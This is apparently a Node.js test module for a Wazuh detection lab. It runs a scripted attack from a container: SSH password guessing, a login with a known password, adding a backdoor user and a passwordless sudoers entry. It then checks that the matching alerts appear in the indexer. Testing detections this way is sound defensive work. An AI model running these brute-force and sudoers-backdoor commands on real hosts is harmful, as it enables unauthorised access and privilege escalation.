"use strict";
/**
 * account-compromise-chain exercise, break-it and alert assertion.
 *
 * Driven from a temporary ubuntu:22.04 container on the lab's own Docker
 * network. Nothing LabForge is told to proxy, no host-side credentials.
 * Called by scripts/e2e/electron_lab.js when --slug account-compromise-chain.
 */

const { spawnSync } = require("node:child_process");

const ATTACKER_NAME = "lf-attacker-b1";
const ATTACKER_IMAGE = "ubuntu:22.04";
const NO_TOOLS = 90;

// Installs what the attacker needs. A mirror can fail for a moment, so it tries three times, and
// without the tools it ends with its own exit code: every login after that would fail for the wrong reason.
const INSTALL_TOOLS = `
    for try in 1 2 3; do
      apt-get update -qq >/dev/null 2>&1
      apt-get install -y -qq sshpass openssh-client >/dev/null 2>&1
      command -v sshpass >/dev/null && command -v ssh >/dev/null && break
      sleep 10
    done
    command -v sshpass >/dev/null && command -v ssh >/dev/null || { echo "could not install sshpass and ssh" >&2; exit ${NO_TOOLS}; }`;

function sh(cmd, args, opts = {}) {
  const r = spawnSync(cmd, args, { encoding: "utf8", ...opts });
  return {
    code: r.status,
    stdout: (r.stdout || "").trim(),
    stderr: (r.stderr || "").trim(),
  };
}

function nowIso() {
  return new Date().toISOString().replace(/\.\d+Z$/, "Z");
}

// Match a container by compose service name under this lab's project.
function findContainerBySvc(project, svc) {
  const r = sh("docker", [
    "ps",
    "--filter",
    `label=com.docker.compose.project=${project}`,
    "--filter",
    `label=com.docker.compose.service=${svc}`,
    "--format",
    "{{.Names}}",
  ]);
  return r.stdout.split("\n").find(Boolean) || null;
}

// The default network compose names <project>_default; we attach the
// attacker to it so it can reach `victim` and `wazuh-indexer` by name.
function findNetwork(project) {
  const r = sh("docker", [
    "network",
    "ls",
    "--filter",
    `label=com.docker.compose.project=${project}`,
    "--format",
    "{{.Name}}",
  ]);
  return r.stdout.split("\n").find(Boolean) || null;
}

function stopAttacker() {
  sh("docker", ["rm", "-f", ATTACKER_NAME]);
}

// Docker Hub sometimes answers with an error for a moment. Fetch the image before the attack starts.
function fetchAttackerImage(log, run = sh, wait = (s) => spawnSync(process.execPath, ["-e", `setTimeout(() => {}, ${s * 1000})`])) {
  if (run("docker", ["image", "inspect", ATTACKER_IMAGE]).code === 0) return;
  for (let i = 1; ; i += 1) {
    const r = run("docker", ["pull", "-q", ATTACKER_IMAGE]);
    if (r.code === 0) return;
    log(`[b1] could not download ${ATTACKER_IMAGE}, try ${i} of 5: ${r.stderr.slice(0, 300)}`);
    if (i === 5) throw new Error(`the attacker image ${ATTACKER_IMAGE} could not be downloaded: ${r.stderr.slice(0, 300)}`);
    wait(i * 10);
  }
}

// 125 to 127: docker could not start the container or its shell. A failed login is not one of these.
function mustHaveRun(what, r) {
  if (r.code === null || [NO_TOOLS, 125, 126, 127].includes(r.code)) {
    throw new Error(`the ${what} never ran (exit ${r.code}): ${r.stderr.slice(0, 400)}`);
  }
}

async function runExercise({ project, log }) {
  const net = findNetwork(project);
  const victim = findContainerBySvc(project, "victim");
  if (!net || !victim) {
    throw new Error(
      `missing lab resources under project ${project}: net=${net || "?"} victim=${victim || "?"}`,
    );
  }
  stopAttacker();
  fetchAttackerImage(log);
  const attackStart = nowIso();
  log(`[b1] attack starts at ${attackStart}, network=${net}`);
  const script = `
    set +e
${INSTALL_TOOLS}
    # At least 10 wrong password attempts within 2 minutes.
    for i in $(seq 1 10); do
      sshpass -p "wrong$i" ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=5 jdoe@victim 'true' 2>/dev/null
      echo "wrong$i: $?"
    done
    echo "---- correct login + attack ----"
    sshpass -p password123 ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null jdoe@victim \\
      "echo password123 | sudo -S useradd -m svc-backup 2>&1; \\
       echo DONE_USERADD; \\
       echo password123 | sudo -S bash -c \\"echo 'jdoe ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers\\" 2>&1; \\
       echo DONE_SUDOERS"
  `;
  const r = sh("docker", [
    "run",
    "--rm",
    "--name",
    ATTACKER_NAME,
    "--network",
    net,
    "-i",
    ATTACKER_IMAGE,
    "bash",
    "-lc",
    script,
  ]);
  const attackEnd = nowIso();
  if (r.code !== 0) {
    log(`[b1] attacker exit=${r.code}, stderr: ${r.stderr.slice(0, 400)}`);
  }
  mustHaveRun("attack", r);
  log(`[b1] attack ends at ${attackEnd}`);
  return { attackStart, attackEnd, attackerStdout: r.stdout };
}

async function runReset({ project, log }) {
  const net = findNetwork(project);
  if (!net) throw new Error("reset: no network for project " + project);
  stopAttacker();
  fetchAttackerImage(log);
  log("[b1] reset starts");
  const script = `
    set +e
${INSTALL_TOOLS}
    sshpass -p password123 ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null jdoe@victim \\
      "echo password123 | sudo -S userdel -r svc-backup 2>&1; \\
       echo DONE_USERDEL; \\
       echo password123 | sudo -S sed -i '/^jdoe ALL=(ALL) NOPASSWD:ALL\\$/d' /etc/sudoers 2>&1; \\
       echo DONE_SUDOERS_RESET"
  `;
  const r = sh("docker", [
    "run",
    "--rm",
    "--name",
    ATTACKER_NAME,
    "--network",
    net,
    "-i",
    ATTACKER_IMAGE,
    "bash",
    "-lc",
    script,
  ]);
  log(`[b1] reset exit=${r.code}`);
  mustHaveRun("reset", r);
  return r.stdout;
}

function stopAgent({ project, log }) {
  const victim = findContainerBySvc(project, "victim");
  if (!victim) throw new Error("stop-agent: no victim container for " + project);
  sh("docker", ["exec", "-u", "0", victim, "/var/ossec/bin/wazuh-control", "stop"]);
  const r = sh("docker", [
    "exec",
    "-u",
    "0",
    victim,
    "sh",
    "-c",
    "pgrep -f 'wazuh-(agentd|execd|modulesd|logcollector|syscheckd)' >/dev/null && echo RUNNING || echo STOPPED",
  ]);
  log(`[b1] after wazuh-control stop: ${r.stdout}`);
  return { stopped: victim, state: r.stdout };
}

function stopVictim({ project, log }) {
  const victim = findContainerBySvc(project, "victim");
  if (!victim) throw new Error("stop-victim: no victim container for " + project);
  sh("docker", ["stop", victim]);
  log(`[b1] stopped ${victim}`);
  return { stopped: victim };
}

function queryIndexer(indexer, attackStart) {
  const query = {
    size: 1000,
    sort: [{ "@timestamp": "asc" }],
    _source: [
      "@timestamp",
      "rule.id",
      "rule.description",
      "rule.level",
      "agent.name",
      "data.srcuser",
      "data.dstuser",
      "syscheck.path",
      "syscheck.event",
    ],
    query: {
      bool: {
        must: [
          { term: { "agent.name": "victim" } },
          { range: { "@timestamp": { gte: attackStart } } },
        ],
      },
    },
  };
  const r = sh("docker", [
    "exec",
    "-i",
    indexer,
    "curl",
    "-sk",
    "-u",
    "kibanaserver:kibanaserver",
    "-H",
    "Content-Type: application/json",
    "-X",
    "POST",
    "https://localhost:9200/wazuh-alerts-*/_search",
    "-d",
    JSON.stringify(query),
  ]);
  if (r.code !== 0) return null;
  try {
    const body = JSON.parse(r.stdout);
    return (body.hits?.hits || []).map((h) => h._source || {});
  } catch {
    return null;
  }
}

// Poll the indexer until every required alert has arrived, or timeout.
// Wazuh indexes auth.log events ~60-120s after they happen; the useradd
// FIM event shows up faster, so a flat wait would need to be too long.
async function readAlerts({ project, attackStart, log, timeoutSeconds = 240, pollSeconds = 10 }) {
  const indexer = findContainerBySvc(project, "wazuh-indexer");
  if (!indexer) throw new Error("no indexer container for " + project);
  const deadline = Date.now() + timeoutSeconds * 1000;
  let last = [];
  let tries = 0;
  while (Date.now() < deadline) {
    await new Promise((r) => setTimeout(r, pollSeconds * 1000));
    tries += 1;
    const hits = queryIndexer(indexer, attackStart) || [];
    last = hits;
    const summary = summarizeAlerts(hits);
    log(`[b1] indexer poll ${tries}: total=${summary.total} missing=${summary.missing.length}`);
    if (summary.missing.length === 0) return hits;
  }
  return last;
}

// Required alerts for the attack. Rule 5403 (first-time sudo) is NOT in
// here: it only fires on the first successful sudo for a user, and the
// second attack after reset would not raise it.
// Rule IDs come back from the indexer as STRINGS (e.g. "5503"), not
// numbers. Normalize by calling ruleId() so matchers can use ===.
function ruleId(a) {
  const id = a?.rule?.id;
  return id == null ? null : Number(id);
}

const REQUIRED = [
  { name: "failed SSH login (sshd / PAM)", match: (a) => [5760, 5503].includes(ruleId(a)) },
  // Wazuh's default Ubuntu 22.04 ruleset fires rule 5501 (PAM: Login
  // session opened) on a successful ssh login; the sshd-specific 5715
  // doesn't trigger without an extra log format. Accept either.
  { name: "successful SSH login", match: (a) => [5715, 5501].includes(ruleId(a)) },
  { name: "sudo to root", match: (a) => ruleId(a) === 5402 },
  {
    // Wazuh composites suppress their base rule when both would fire on
    // the same log line. For the account-compromise chain the useradd
    // log line matches rule 40501 "Attacks followed by the addition of
    // an user" (level 15) when 4+ attack-group events preceded it
    // within 300s, and in that case rule 5902 "New user added" is NOT
    // also written to alerts.json. Accept either as evidence that the
    // useradd event was detected: 40501 is strictly a superset, since
    // its if_group=adduser requires the same useradd log line.
    name: "new user added",
    match: (a) => [5902, 40501].includes(ruleId(a)),
  },
  // Wazuh rule 550 "Integrity checksum changed" is the syscheck FIM
  // alert. It carries syscheck.path. Rule 5902 looks similar but is a
  // user-add log alert with no syscheck data, so it doesn't prove the
  // file was watched. The fix for inconsistent 550 firing on single-file
  // watches is the entrypoint change (watch /etc with restrict), not a
  // wider matcher.
  { name: "FIM /etc/passwd modified", match: (a) => ruleId(a) === 550 && a.syscheck?.path === "/etc/passwd" },
  { name: "FIM /etc/sudoers modified", match: (a) => ruleId(a) === 550 && a.syscheck?.path === "/etc/sudoers" },
];

// Brute-force rules Wazuh ships by default:
//   5712 sshd: brute force trying to get access to the system
//   5763 sshd: Multiple authentication failures
const BRUTE_FORCE_RULES = [5712, 5763];

function summarizeAlerts(alerts) {
  const found = {};
  const missing = [];
  for (const r of REQUIRED) {
    const match = alerts.find((a) => r.match(a));
    if (match) {
      found[r.name] = {
        rule_id: match.rule?.id,
        level: match.rule?.level,
        description: match.rule?.description,
        at: match["@timestamp"],
      };
    } else {
      missing.push(r.name);
    }
  }
  const bruteForce = alerts.find((a) => BRUTE_FORCE_RULES.includes(ruleId(a)));
  return {
    total: alerts.length,
    found,
    missing,
    brute_force_rule: bruteForce ? ruleId(bruteForce) : null,
  };
}

module.exports = {
  fetchAttackerImage,
  mustHaveRun,
  runExercise,
  runReset,
  stopAgent,
  stopVictim,
  readAlerts,
  summarizeAlerts,
  stopAttacker,
  ATTACKER_NAME,
};
